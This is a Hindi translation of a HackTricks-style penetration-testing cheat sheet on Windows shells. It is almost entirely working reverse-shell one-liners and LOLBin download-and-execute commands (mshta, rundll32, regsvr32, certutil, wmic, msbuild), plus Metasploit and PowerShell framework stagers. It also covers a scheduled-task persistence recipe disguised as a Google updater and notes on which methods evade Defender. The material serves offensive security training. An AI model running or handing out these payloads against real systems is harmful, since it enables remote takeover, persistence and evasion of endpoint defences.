# <span class="translation-source-anchor" id="shells---windows"></span>शेल - Windows

{{#include ../../banners/hacktricks-training.md}}

## Lolbas

पृष्ठ [lolbas-project.github.io](https://lolbas-project.github.io/) Windows के लिए है, ठीक वैसे ही जैसे [https://gtfobins.github.io/](https://gtfobins.github.io/) Linux के लिए है।<sup>[[13]](#references)[[14]](#references)</sup>
Windows प्रक्रिया सुरक्षा के लिए एक्सेस टोकन और विशेषाधिकारों का उपयोग करता है, और Windows 11 में एक वैकल्पिक `sudo` कमांड भी शामिल है।<sup>[[11]](#references)[[12]](#references)</sup> यह जानना उपयोगी है कि कुछ **बाइनरी** का अप्रत्याशित कार्रवाइयाँ करने के लिए (दुरु)पयोग **कैसे** किया जा सकता है, जैसे **मनमाना कोड निष्पादित करना**।<sup>[[13]](#references)</sup>

नीचे संकलित बुनियादी Windows रिवर्स-शेल पेलोड HighOn.Coffee और PayloadsAllTheThings की चीट शीट में भी दर्ज हैं; लक्ष्य के लिए पाथ और इंस्टॉल किए गए इंटरप्रेटर समायोजित करें।<sup>[[1]](#references)[[4]](#references)</sup>

## NC

```bash
nc.exe -e cmd.exe <Attacker_IP> <PORT>
```

## NCAT

पीड़ित

```
ncat.exe <Attacker_IP> <PORT>  -e "cmd.exe /c (cmd.exe  2>&1)"
#Encryption to bypass firewall
ncat.exe <Attacker_IP> <PORT eg.443> --ssl -e "cmd.exe /c (cmd.exe  2>&1)"
```

हमलावर

```
ncat -l <PORT>
#Encryption to bypass firewall
ncat -l <PORT eg.443> --ssl
```

## SBD

**[sbd](https://www.kali.org/tools/sbd/) Netcat का एक पोर्टेबल और सुरक्षित विकल्प है**। यह Unix-जैसे सिस्टम और Win32 पर काम करता है। मजबूत एन्क्रिप्शन, प्रोग्राम निष्पादन, अनुकूलन योग्य स्रोत पोर्ट और लगातार पुनःकनेक्शन जैसी सुविधाओं के साथ, sbd TCP/IP संचार के लिए एक बहुमुखी समाधान प्रदान करता है। Windows उपयोगकर्ताओं के लिए, Kali Linux वितरण का sbd.exe संस्करण Netcat के विश्वसनीय विकल्प के रूप में इस्तेमाल किया जा सकता है।<sup>[[15]](#references)</sup>

```bash
# Victims machine
sbd -l -p 4444 -e bash -v -n
listening on port 4444


# Atackers
sbd 10.10.10.10 4444
id
uid=0(root) gid=0(root) groups=0(root)
```

## Python

```bash
#Windows
C:\Python27\python.exe -c "(lambda __y, __g, __contextlib: [[[[[[[(s.connect(('10.11.0.37', 4444)), [[[(s2p_thread.start(), [[(p2s_thread.start(), (lambda __out: (lambda __ctx: [__ctx.__enter__(), __ctx.__exit__(None, None, None), __out[0](lambda: None)][2])(__contextlib.nested(type('except', (), {'__enter__': lambda self: None, '__exit__': lambda __self, __exctype, __value, __traceback: __exctype is not None and (issubclass(__exctype, KeyboardInterrupt) and [True for __out[0] in [((s.close(), lambda after: after())[1])]][0])})(), type('try', (), {'__enter__': lambda self: None, '__exit__': lambda __self, __exctype, __value, __traceback: [False for __out[0] in [((p.wait(), (lambda __after: __after()))[1])]][0]})())))([None]))[1] for p2s_thread.daemon in [(True)]][0] for __g['p2s_thread'] in [(threading.Thread(target=p2s, args=[s, p]))]][0])[1] for s2p_thread.daemon in [(True)]][0] for __g['s2p_thread'] in [(threading.Thread(target=s2p, args=[s, p]))]][0] for __g['p'] in [(subprocess.Popen(['\\windows\\system32\\cmd.exe'], stdout=subprocess.PIPE, stderr=subprocess.STDOUT, stdin=subprocess.PIPE))]][0])[1] for __g['s'] in [(socket.socket(socket.AF_INET, socket.SOCK_STREAM))]][0] for __g['p2s'], p2s.__name__ in [(lambda s, p: (lambda __l: [(lambda __after: __y(lambda __this: lambda: (__l['s'].send(__l['p'].stdout.read(1)), __this())[1] if True else __after())())(lambda: None) for __l['s'], __l['p'] in [(s, p)]][0])({}), 'p2s')]][0] for __g['s2p'], s2p.__name__ in [(lambda s, p: (lambda __l: [(lambda __after: __y(lambda __this: lambda: [(lambda __after: (__l['p'].stdin.write(__l['data']), __after())[1] if (len(__l['data']) > 0) else __after())(lambda: __this()) for __l['data'] in [(__l['s'].recv(1024))]][0] if True else __after())())(lambda: None) for __l['s'], __l['p'] in [(s, p)]][0])({}), 's2p')]][0] for __g['os'] in [(__import__('os', __g, __g))]][0] for __g['socket'] in [(__import__('socket', __g, __g))]][0] for __g['subprocess'] in [(__import__('subprocess', __g, __g))]][0] for __g['threading'] in [(__import__('threading', __g, __g))]][0])((lambda f: (lambda x: x(x))(lambda y: f(lambda: y(y)()))), globals(), __import__('contextlib'))"
```

## Perl

```bash
perl -e 'use Socket;$i="ATTACKING-IP";$p=80;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'
perl -MIO -e '$c=new IO::Socket::INET(PeerAddr,"ATTACKING-IP:80");STDIN->fdopen($c,r);$~->fdopen($c,w);system$_ while<>;'
```

## Ruby

```bash
#Windows
ruby -rsocket -e 'c=TCPSocket.new("[IPADDR]","[PORT]");while(cmd=c.gets);IO.popen(cmd,"r"){|io|c.print io.read}end'
```

## Lua

```bash
lua5.1 -e 'local host, port = "127.0.0.1", 4444 local socket = require("socket") local tcp = socket.tcp() local io = require("io") tcp:connect(host, port); while true do local cmd, status, partial = tcp:receive() local f = io.popen(cmd, 'r') local s = f:read("*a") f:close() tcp:send(s) if status == "closed" then break end end tcp:close()'
```

## OpenSSH

हमलावर (Kali)

```bash
openssl req -x509 -newkey rsa:4096 -keyout key.pem -out cert.pem -days 365 -nodes #Generate certificate
openssl s_server -quiet -key key.pem -cert cert.pem -port <l_port> #Here you will be able to introduce the commands
openssl s_server -quiet -key key.pem -cert cert.pem -port <l_port2> #Here yo will be able to get the response
```

पीड़ित

```bash
#Linux
openssl s_client -quiet -connect <ATTACKER_IP>:<PORT1>|/bin/bash|openssl s_client -quiet -connect <ATTACKER_IP>:<PORT2>

#Windows
openssl.exe s_client -quiet -connect <ATTACKER_IP>:<PORT1>|cmd.exe|openssl s_client -quiet -connect <ATTACKER_IP>:<PORT2>
```

## Powershell

```bash
powershell -exec bypass -c "(New-Object Net.WebClient).Proxy.Credentials=[Net.CredentialCache]::DefaultNetworkCredentials;iwr('http://10.2.0.5/shell.ps1')|iex"
powershell "IEX(New-Object Net.WebClient).downloadString('http://10.10.14.9:8000/ipw.ps1')"
Start-Process -NoNewWindow powershell "IEX(New-Object Net.WebClient).downloadString('http://10.222.0.26:8000/ipst.ps1')"
echo IEX(New-Object Net.WebClient).DownloadString('http://10.10.14.13:8000/PowerUp.ps1') | powershell -noprofile
```

नेटवर्क कॉल करने वाली प्रक्रिया: **powershell.exe**\
डिस्क पर लिखा गया पेलोड: **नहीं** (_कम-से-कम procmon से खोजने पर कहीं नहीं मिला !_)।<sup>[[5]](#references)</sup>

```bash
powershell -exec bypass -f \\webdavserver\folder\payload.ps1
```

नेटवर्क कॉल करने वाली प्रक्रिया: **svchost.exe**\
डिस्क पर लिखा गया पेलोड: **WebDAV क्लाइंट का स्थानीय कैश**।<sup>[[5]](#references)</sup>

**एक-पंक्ति:**

```bash
$client = New-Object System.Net.Sockets.TCPClient("10.10.10.10",80);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2  = $sendback + "PS " + (pwd).Path + "> ";$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()
```

**इस दस्तावेज़ के अंत में विभिन्न PowerShell शेल के बारे में अधिक जानकारी प्राप्त करें**

## Mshta

- [यहाँ से](https://arno0x0x.wordpress.com/2017/11/20/windows-oneliners-to-download-remote-payload-and-execute-arbitrary-code/)।<sup>[[5]](#references)</sup>

```bash
mshta vbscript:Close(Execute("GetObject(""script:http://webserver/payload.sct"")"))
```

```bash
mshta http://webserver/payload.hta
```

```bash
mshta \\webdavserver\folder\payload.hta
```

#### <span class="translation-source-anchor" id="example-of-hta-psh-reverse-shell-use-hta-to-download-and-execute-ps-backdoor"></span>**hta-psh रिवर्स शेल का उदाहरण (hta का उपयोग करके PS बैकडोर डाउनलोड और निष्पादित करें)**

```xml
 <scRipt language="VBscRipT">CreateObject("WscrIpt.SheLL").Run "powershell -ep bypass -w hidden IEX (New-ObjEct System.Net.Webclient).DownloadString('http://119.91.129.12:8080/1.ps1')"</scRipt>
```

**आप hta स्टेजर का उपयोग करके Koadic ज़ॉम्बी बहुत आसानी से डाउनलोड और निष्पादित कर सकते हैं**।<sup>[[3]](#references)</sup>

#### <span class="translation-source-anchor" id="hta-example"></span>hta का उदाहरण

[**यहाँ से**](https://gist.github.com/Arno0x/91388c94313b70a9819088ddf760683f)।<sup>[[7]](#references)</sup>

```xml
<html>
<head>
<HTA:APPLICATION ID="HelloExample">
<script language="jscript">
        var c = "cmd.exe /c calc.exe";
        new ActiveXObject('WScript.Shell').Run(c);
</script>
</head>
<body>
<script>self.close();</script>
</body>
</html>
```

#### **mshta - sct**

[**यहाँ से**](https://gist.github.com/Arno0x/e472f58f3f9c8c0c941c83c58f254e17)।<sup>[[8]](#references)</sup>

```xml
<?XML version="1.0"?>
<!-- rundll32.exe javascript:"\..\mshtml,RunHTMLApplication ";o=GetObject("script:http://webserver/scriplet.sct");window.close();  -->
<!-- mshta vbscript:Close(Execute("GetObject(""script:http://webserver/scriplet.sct"")")) -->
<!-- mshta vbscript:Close(Execute("GetObject(""script:C:\local\path\scriptlet.sct"")")) -->
<scriptlet>
<public>
</public>
<script language="JScript">
<![CDATA[
    var r = new ActiveXObject("WScript.Shell").Run("calc.exe");
]]>
</script>
</scriptlet>
```

#### **Mshta - Metasploit**

```bash
use exploit/windows/misc/hta_server
msf exploit(windows/misc/hta_server) > set srvhost 192.168.1.109
msf exploit(windows/misc/hta_server) > set lhost 192.168.1.109
msf exploit(windows/misc/hta_server) > exploit
```

```bash
Victim> mshta.exe //192.168.1.109:8080/5EEiDSd70ET0k.hta #The file name is given in the output of metasploit
```

**Defender द्वारा पता लगाया गया**

## **Rundll32**

[**DLL का hello world उदाहरण**](https://github.com/carterjones/hello-world-dll)

- [यहाँ से](https://arno0x0x.wordpress.com/2017/11/20/windows-oneliners-to-download-remote-payload-and-execute-arbitrary-code/)।<sup>[[5]](#references)</sup>

```bash
rundll32 \\webdavserver\folder\payload.dll,entrypoint
```

```bash
rundll32.exe javascript:"\..\mshtml,RunHTMLApplication";o=GetObject("script:http://webserver/payload.sct");window.close();
```

**Defender द्वारा पता लगाया गया**

**Rundll32 - sct**

[mshta - sct](#mshta-sct) सेक्शन में दिखाए गए स्क्रिप्टलेट का पुनः उपयोग करें; उसकी शुरुआती टिप्पणी में संबंधित `rundll32.exe` लॉन्चर शामिल है।<sup>[[8]](#references)</sup>

#### **Rundll32 - Metasploit**

```bash
use windows/smb/smb_delivery
run
#You will be given the command to run in the victim: rundll32.exe \\10.2.0.5\Iwvc\test.dll,0
```

**Rundll32 - Koadic**

```bash
use stager/js/rundll32_js
set SRVHOST 192.168.1.107
set ENDPOINT sales
run
#Koadic will tell you what you need to execute inside the victim, it will be something like:
rundll32.exe javascript:"\..\mshtml, RunHTMLApplication ";x=new%20ActiveXObject("Msxml2.ServerXMLHTTP.6.0");x.open("GET","http://10.2.0.5:9997/ownmG",false);x.send();eval(x.responseText);window.close();
```

## Regsvr32

- [यहाँ से](https://arno0x0x.wordpress.com/2017/11/20/windows-oneliners-to-download-remote-payload-and-execute-arbitrary-code/)।<sup>[[5]](#references)</sup>

```bash
regsvr32 /u /n /s /i:http://webserver/payload.sct scrobj.dll
```

```
regsvr32 /u /n /s /i:\\webdavserver\folder\payload.sct scrobj.dll
```

**Defender द्वारा पता लगाया गया**

#### <span class="translation-source-anchor" id="regsvr32--arbitrary-dll-export-with-i-argument-gatekeeping--persistence"></span>Regsvr32 – /i आर्ग्युमेंट के साथ मनमाना DLL एक्सपोर्ट (गेटकीपिंग और पर्सिस्टेंस)

रिमोट स्क्रिप्टलेट लोड करने के अलावा (`scrobj.dll`), `regsvr32.exe` स्थानीय DLL लोड करेगा और उसके `DllRegisterServer`/`DllUnregisterServer` एक्सपोर्ट को लागू करेगा। कस्टम लोडर अक्सर हस्ताक्षरित LOLBin के साथ घुल-मिलकर मनमाना कोड चलाने के लिए इसका दुरुपयोग करते हैं। वास्तविक दुनिया में देखे गए ट्रेडक्राफ्ट के दो नोट:<sup>[[6]](#references)</sup>

- द्वारपाल तर्क: यदि `/i:<arg>` के ज़रिए कोई विशिष्ट स्विच पास न किया जाए, तो DLL बंद हो जाती है; उदाहरण के लिए, Chromium रेंडरर चिल्ड्रन की नकल करने के लिए `/i:--type=renderer`। इससे अनजाने में निष्पादन कम होता है और सैंडबॉक्स को बाधा पहुँचती है।
- स्थायित्व: DLL को साइलेंट मोड में, उच्च विशेषाधिकारों के साथ और आवश्यक `/i` आर्ग्युमेंट देकर चलाने के लिए `regsvr32` शेड्यूल करें, और इसे अपडेटर टास्क के रूप में छिपाएँ:
  ```powershell
  Register-ScheduledTask \
    -Action (New-ScheduledTaskAction -Execute "regsvr32" -Argument "/s /i:--type=renderer \"%APPDATA%\Microsoft\SystemCertificates\<name>.dll\"") \
    -Trigger (New-ScheduledTaskTrigger -Once -At (Get-Date).AddMinutes(1) -RepetitionInterval (New-TimeSpan -Minutes 1)) \
    -TaskName 'GoogleUpdaterTaskSystem196.6.2928.90.{FD10B0DF-...}' \
    -TaskPath '\\GoogleSystem\\GoogleUpdater' \
    -Settings (New-ScheduledTaskSettingsSet -AllowStartIfOnBatteries -DontStopIfGoingOnBatteries -ExecutionTimeLimit 0 -DontStopOnIdleEnd) \
    -RunLevel Highest
  ```

यह भी देखें: ClickFix का क्लिपबोर्ड-से-PowerShell वैरिएंट, जो JS लोडर को स्टेज करता है और बाद में `regsvr32` के साथ स्थायित्व बनाए रखता है।<sup>[[6]](#references)</sup>
{{#ref}}
../../generic-methodologies-and-resources/phishing-methodology/clipboard-hijacking.md
{{#endref}}


[**यहाँ से**](https://gist.github.com/Arno0x/81a8b43ac386edb7b437fe1408b15da1)।<sup>[[9]](#references)</sup>

```html
<?XML version="1.0"?>
<!-- regsvr32 /u /n /s /i:http://webserver/regsvr32.sct scrobj.dll -->
<!-- regsvr32 /u /n /s /i:\\webdavserver\folder\regsvr32.sct scrobj.dll -->
<scriptlet>
<registration
    progid="PoC"
    classid="{10001111-0000-0000-0000-0000FEEDACDC}" >
    <script language="JScript">
        <![CDATA[
            var r = new ActiveXObject("WScript.Shell").Run("calc.exe");
        ]]>
</script>
</registration>
</scriptlet>
```

#### **Regsvr32 - Metasploit**

```bash
use multi/script/web_delivery
set target 3
set payload windows/meterpreter/reverse/tcp
set lhost 10.2.0.5
run
#You will be given the command to run in the victim: regsvr32 /s /n /u /i:http://10.2.0.5:8080/82j8mC8JBblt.sct scrobj.dll
```

**आप stager regsvr का उपयोग करके Koadic ज़ॉम्बी को बहुत आसानी से डाउनलोड और निष्पादित कर सकते हैं**।<sup>[[3]](#references)</sup>

## Certutil

- [यहाँ से](https://arno0x0x.wordpress.com/2017/11/20/windows-oneliners-to-download-remote-payload-and-execute-arbitrary-code/)।<sup>[[5]](#references)</sup>

B64dll डाउनलोड करें, उसे डिकोड करें और निष्पादित करें।<sup>[[5]](#references)</sup>

```bash
certutil -urlcache -split -f http://webserver/payload.b64 payload.b64 & certutil -decode payload.b64 payload.dll & C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil /logfile= /LogToConsole=false /u payload.dll
```

B64exe डाउनलोड करें, उसे डिकोड करें और निष्पादित करें।<sup>[[5]](#references)</sup>

```bash
certutil -urlcache -split -f http://webserver/payload.b64 payload.b64 & certutil -decode payload.b64 payload.exe & payload.exe
```

**Defender द्वारा पता लगाया गया**

## **Cscript/Wscript**

```bash
powershell.exe -c "(New-Object System.NET.WebClient).DownloadFile('http://10.2.0.5:8000/reverse_shell.vbs',\"$env:temp\test.vbs\");Start-Process %windir%\system32\cscript.exe \"$env:temp\test.vbs\""
```

**Cscript - Metasploit**

```bash
msfvenom -p cmd/windows/reverse_powershell lhost=10.2.0.5 lport=4444 -f vbs > shell.vbs
```

**Defender द्वारा पता लगाया गया**

## PS-Bat

```bash
\\webdavserver\folder\batchfile.bat
```

नेटवर्क कॉल करने वाली प्रक्रिया: **svchost.exe**\
डिस्क पर लिखा गया पेलोड: **WebDAV क्लाइंट का स्थानीय कैश**।<sup>[[5]](#references)</sup>

```bash
msfvenom -p cmd/windows/reverse_powershell lhost=10.2.0.5 lport=4444 > shell.bat
impacket-smbserver -smb2support kali `pwd`
```

```bash
\\10.8.0.3\kali\shell.bat
```

**Defender द्वारा पता लगाया गया**

## **MSIExec**

हमलावर

```
msfvenom -p windows/meterpreter/reverse_tcp lhost=10.2.0.5 lport=1234 -f msi > shell.msi
python -m SimpleHTTPServer 80
```

Victim:

```
victim> msiexec /quiet /i \\10.2.0.5\kali\shell.msi
```

**पता लगाया गया**

## **Wmic**

- [यहाँ से](https://arno0x0x.wordpress.com/2017/11/20/windows-oneliners-to-download-remote-payload-and-execute-arbitrary-code/)।<sup>[[5]](#references)</sup>

```bash
wmic os get /format:"https://webserver/payload.xsl"
```

उदाहरण xsl फ़ाइल [यहाँ से](https://gist.github.com/Arno0x/fa7eb036f6f45333be2d6d2fd075d6a7)।<sup>[[10]](#references)</sup>

```xml
<?xml version='1.0'?>
<stylesheet xmlns="http://www.w3.org/1999/XSL/Transform" xmlns:ms="urn:schemas-microsoft-com:xslt" xmlns:user="placeholder" version="1.0">
<output method="text"/>
    <ms:script implements-prefix="user" language="JScript">
        <![CDATA[
            var r = new ActiveXObject("WScript.Shell").Run("cmd.exe /c echo IEX(New-Object Net.WebClient).DownloadString('http://10.2.0.5/shell.ps1') | powershell -noprofile -");
        ]]>
    </ms:script>
</stylesheet>
```

**पता नहीं चला**

**आप stager wmic का इस्तेमाल करके Koadic zombie को बहुत आसानी से डाउनलोड करके चला सकते हैं**।<sup>[[3]](#references)</sup>

## Msbuild

- [यहाँ से](https://arno0x0x.wordpress.com/2017/11/20/windows-oneliners-to-download-remote-payload-and-execute-arbitrary-code/)।<sup>[[5]](#references)</sup>

```
cmd /V /c "set MB="C:\Windows\Microsoft.NET\Framework64\v4.0.30319\MSBuild.exe" & !MB! /noautoresponse /preprocess \\webdavserver\folder\payload.xml > payload.xml & !MB! payload.xml"
```

यह प्रोजेक्ट MSBuildShell को एक PowerShell होस्ट के रूप में दस्तावेज़ित करता है, जो एप्लिकेशन व्हाइटलिस्टिंग और `powershell.exe` प्रतिबंधों को बायपास कर सकता है और PowerShell जैसी शेल उपलब्ध कराता है।<sup>[[16]](#references)</sup>\
बस इसे डाउनलोड करें और चलाएँ: [https://raw.githubusercontent.com/Cn33liz/MSBuildShell/master/MSBuildShell.csproj](https://raw.githubusercontent.com/Cn33liz/MSBuildShell/master/MSBuildShell.csproj)।<sup>[[16]](#references)</sup>

```
C:\Windows\Microsoft.NET\Framework\v4.0.30319\msbuild.exe MSBuildShell.csproj
```

**पता नहीं चला**

एक दुर्भावनापूर्ण C# प्रोजेक्ट [Visual Studio में खुलने पर MSBuild डिज़ाइन-टाइम टारगेट भी चला सकता है](../../desktop-application-security/visual-studio-project-msbuild-execution.md), इससे पहले कि कोई स्पष्ट रूप से `MSBuild.exe` चलाए या प्रोजेक्ट बनाए।<sup>[[28]](#references)</sup>

### <span class="translation-source-anchor" id="precompiled-net-tasks"></span>पूर्व-संकलित .NET टास्क

प्रोजेक्ट में इनलाइन C# एम्बेड करने के बजाय, `UsingTask` के साथ **पूर्व-संकलित टास्क DLL** रजिस्टर करें।<sup>[[29]](#references)</sup> संदर्भित क्लास को `Microsoft.Build.Framework.ITask` लागू करना होगा, आम तौर पर `Microsoft.Build.Utilities.Task` से इनहेरिट करके और `Execute()` को ओवरराइड करके। कोई भी .NET DLL पर्याप्त नहीं है।<sup>[[30]](#references)</sup>

Netskope ने निम्न प्रोजेक्ट फ़ाइल (`NovosUpdater.csproj`) को, उपयोगकर्ता द्वारा लिखे जा सकने वाले डायरेक्टरी में रखे, नाम बदले हुए Microsoft-सिग्नेचर .NET Framework MSBuild एक्ज़ीक्यूटेबल (`NovosUpdater.exe`) और इसके टास्क DLL के साथ दस्तावेज़ित किया। टारगेट इनलाइन `CodeTaskFactory` बॉडी के बिना DLL-आधारित टास्क चलाता है।<sup>[[31]](#references)</sup>

```xml
<?xml version="1.0" encoding="utf-8"?>
<Project DefaultTargets="Default" ToolsVersion="4.0" xmlns="http://schemas.microsoft.com/developer/msbuild/2003">
  <UsingTask TaskName="PhoneNumbers.Internal.DelegatingHandler" AssemblyFile="PhoneNumbers.dll" Runtime="CLR4" Architecture="*" />
  <Target Name="Default">
    <DelegatingHandler />
  </Target>
</Project>
```

दस्तावेज़ित इनवोकेशन नाम बदले हुए MSBuild एक्ज़ीक्यूटेबल का उपयोग करता है:<sup>[[31]](#references)</sup>

```cmd
NovosUpdater.exe /nologo NovosUpdater.csproj /nodereuse:false
```

**असेंबली लोडिंग:** रिलेटिव `AssemblyFile` का पथ उस प्रोजेक्ट या targets फ़ाइल की डायरेक्टरी के सापेक्ष तय होता है जिसमें `UsingTask` घोषित है, **शेल की मौजूदा डायरेक्टरी के सापेक्ष नहीं**। केवल रजिस्टर करने से असेंबली लोड नहीं होती। MSBuild इसे तब लोड करता है जब टास्क पहली बार इस्तेमाल होता है।<sup>[[29]](#references)</sup>

**रनटाइम और आर्किटेक्चर:** `Runtime="CLR4"` के लिए .NET Framework MSBuild आवश्यक है। `dotnet build` द्वारा उपयोग किया जाने वाला MSBuild का .NET संस्करण `CLR4` टास्क नहीं चला सकता। यदि चल रहा इंजन अनुरोधित रनटाइम या आर्किटेक्चर से मेल नहीं खाता, तो MSBuild टास्क को उसी प्रक्रिया में चलाने के बजाय अलग टास्क-होस्ट प्रक्रिया का उपयोग कर सकता है।<sup>[[29]](#references)</sup>

## **CSC**

पीड़ित की मशीन पर C# कोड कंपाइल करें।<sup>[[17]](#references)[[18]](#references)</sup>

```
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\csc.exe /unsafe /out:shell.exe shell.cs
```

आप एक बुनियादी C# रिवर्स शेल यहाँ से डाउनलोड कर सकते हैं: [https://gist.github.com/BankSecurity/55faad0d0c4259c623147db79b2a83cc](https://gist.github.com/BankSecurity/55faad0d0c4259c623147db79b2a83cc)

**पता नहीं चला**

## **Regasm/Regsvc**

- [यहाँ से](https://arno0x0x.wordpress.com/2017/11/20/windows-oneliners-to-download-remote-payload-and-execute-arbitrary-code/).<sup>[[5]](#references)</sup>

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\regasm.exe /u \\webdavserver\folder\payload.dll
```

**मैंने इसे आज़माया नहीं है**

[**https://gist.github.com/Arno0x/71ea3afb412ec1a5490c657e58449182**](https://gist.github.com/Arno0x/71ea3afb412ec1a5490c657e58449182).<sup>[[2]](#references)</sup>

## Odbcconf

- [यहाँ से](https://arno0x0x.wordpress.com/2017/11/20/windows-oneliners-to-download-remote-payload-and-execute-arbitrary-code/).<sup>[[5]](#references)</sup>

```bash
odbcconf /s /a {regsvr \\webdavserver\folder\payload_dll.txt}
```

**मैंने इसे आज़माया नहीं है**

[**https://gist.github.com/Arno0x/45043f0676a55baf484cbcd080bbf7c2**](https://gist.github.com/Arno0x/45043f0676a55baf484cbcd080bbf7c2).<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="powershell-shells"></span>Powershell शेल

### PS-Nishang

[https://github.com/samratashok/nishang](https://github.com/samratashok/nishang)

**Shells** फ़ोल्डर में कई अलग-अलग शेल हैं। Invoke-_PowerShellTcp.ps1_ को डाउनलोड और निष्पादित करने के लिए, स्क्रिप्ट की एक प्रति बनाएँ और फ़ाइल के अंत में यह जोड़ें:<sup>[[19]](#references)</sup>

```
Invoke-PowerShellTcp -Reverse -IPAddress 10.2.0.5 -Port 4444
```

स्क्रिप्ट को वेब सर्वर पर उपलब्ध कराएँ और पीड़ित के सिस्टम पर इसे निष्पादित करें:<sup>[[19]](#references)[[20]](#references)[[21]](#references)</sup>

```
powershell -exec bypass -c "iwr('http://10.11.0.134/shell2.ps1')|iex"
```

Defender इसे (अभी तक, 3/04/2019) दुर्भावनापूर्ण कोड के रूप में नहीं पहचानता।

**TODO: Nishang के अन्य शेल जाँचें**

### **PS-Powercat**

[**https://github.com/besimorhino/powercat**](https://github.com/besimorhino/powercat)

इसे डाउनलोड करें, वेब सर्वर शुरू करें, लिसनर शुरू करें और पीड़ित के सिस्टम पर इसे निष्पादित करें:<sup>[[22]](#references)</sup>

```
 powershell -exec bypass -c "iwr('http://10.2.0.5/powercat.ps1')|iex;powercat -c 10.2.0.5 -p 4444 -e cmd"
```

Defender इसे (अभी तक, 3/04/2019) दुर्भावनापूर्ण कोड के रूप में नहीं पहचानता।

**powercat द्वारा दिए गए अन्य विकल्प:**

बाइंड शेल, रिवर्स शेल (TCP, UDP, DNS), पोर्ट रीडायरेक्ट, अपलोड/डाउनलोड, पेलोड जनरेट करना, फ़ाइलें उपलब्ध कराना...<sup>[[22]](#references)</sup>

```
Serve a cmd Shell:
    powercat -l -p 443 -e cmd
Send a cmd Shell:
    powercat -c 10.1.1.1 -p 443 -e cmd
Send a powershell:
    powercat -c 10.1.1.1 -p 443 -ep
Send a powershell UDP:
    powercat -c 10.1.1.1 -p 443 -ep -u
TCP Listener to TCP Client Relay:
    powercat -l -p 8000 -r tcp:10.1.1.16:443
Generate a reverse tcp payload which connects back to 10.1.1.15 port 443:
    powercat -c 10.1.1.15 -p 443 -e cmd -g
Start A Persistent Server That Serves a File:
    powercat -l -p 443 -i C:\inputfile -rep
```

### Empire

[https://github.com/EmpireProject/Empire](https://github.com/EmpireProject/Empire)

एक PowerShell लॉन्चर बनाएँ, उसे फ़ाइल में सहेजें और डाउनलोड करके निष्पादित करें।<sup>[[23]](#references)[[26]](#references)[[27]](#references)</sup>

```
powershell -exec bypass -c "iwr('http://10.2.0.5/launcher.ps1')|iex;powercat -c 10.2.0.5 -p 4444 -e cmd"
```

**दुर्भावनापूर्ण कोड के रूप में पहचाना गया**

### MSF-Unicorn

[https://github.com/trustedsec/unicorn](https://github.com/trustedsec/unicorn)

unicorn का उपयोग करके Metasploit बैकडोर का PowerShell संस्करण बनाएँ।<sup>[[24]](#references)</sup>

```
python unicorn.py windows/meterpreter/reverse_https 10.2.0.5 443
```

बनाए गए resource के साथ msfconsole शुरू करें:<sup>[[24]](#references)</sup>

```
msfconsole -r unicorn.rc
```

_powershell_attack.txt_ फ़ाइल को सर्व करने वाला वेब सर्वर शुरू करें और पीड़ित मशीन पर चलाएँ:<sup>[[24]](#references)</sup>

```
powershell -exec bypass -c "iwr('http://10.2.0.5/powershell_attack.txt')|iex"
```

**दुर्भावनापूर्ण कोड के रूप में पहचाना गया**

## <span class="translation-source-anchor" id="more"></span>और जानकारी

[PS>Attack](https://github.com/jaredhaight/PSAttack) कुछ आक्रामक PS मॉड्यूल पहले से लोड किए हुए (सिफ़र किए गए) PS कंसोल\
[https://gist.github.com/NickTyrer/92344766f1d4d48b15687e5e4bf6f9](https://gist.github.com/NickTyrer/92344766f1d4d48b15687e5e4bf6f93c)[\
WinPWN](https://github.com/SecureThisShit/WinPwn) कुछ आक्रामक PS मॉड्यूल और प्रॉक्सी का पता लगाने की सुविधा (IEX)।<sup>[[25]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [रिवर्स शेल चीट शीट: PHP, ASP, Netcat, Bash और Python](https://highon.coffee/blog/reverse-shell-cheat-sheet/)
- [2] [Arno0x के GitHub Gists](https://gist.github.com/Arno0x)
- [3] [Koadic – COM कमांड और कंट्रोल फ़्रेमवर्क](https://www.hackingarticles.in/koadic-com-command-control-framework/)
- [4] [रिवर्स शेल चीटशीट - PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Reverse%20Shell%20Cheatsheet.md)
- [5] [रिमोट पेलोड डाउनलोड करने और मनमाना कोड चलाने के लिए Windows One-liners](https://arno0x0x.wordpress.com/2017/11/20/windows-oneliners-to-download-remote-payload-and-execute-arbitrary-code/)
- [6] [Check Point Research – शुद्ध पर्दे के पीछे: RAT से बिल्डर और फिर कोडर तक](https://research.checkpoint.com/2025/under-the-pure-curtain-from-rat-to-builder-to-coder/)
- [7] [calc.hta – HTA रिवर्स एक्ज़ीक्यूशन का उदाहरण (Arno0x gist)](https://gist.github.com/Arno0x/91388c94313b70a9819088ddf760683f)
- [8] [scriptlet.sct – mshta/rundll32 scriptlet का उदाहरण (Arno0x gist)](https://gist.github.com/Arno0x/e472f58f3f9c8c0c941c83c58f254e17)
- [9] [regsvr32.sct – Regsvr32 scriptlet का उदाहरण (Arno0x gist)](https://gist.github.com/Arno0x/81a8b43ac386edb7b437fe1408b15da1)
- [10] [wmic.xsl – WMIC XSL स्टाइलशीट का उदाहरण (Arno0x gist)](https://gist.github.com/Arno0x/fa7eb036f6f45333be2d6d2fd075d6a7)
- [11] [एक्सेस टोकन – Win32 ऐप्स (Microsoft Learn)](https://learn.microsoft.com/en-us/windows/win32/secauthz/access-tokens)
- [12] [Windows के लिए Sudo (Microsoft Learn)](https://learn.microsoft.com/en-us/windows/advanced-settings/sudo/)
- [13] [LOLBAS](https://lolbas-project.github.io/)
- [14] [GTFOBins](https://gtfobins.github.io/)
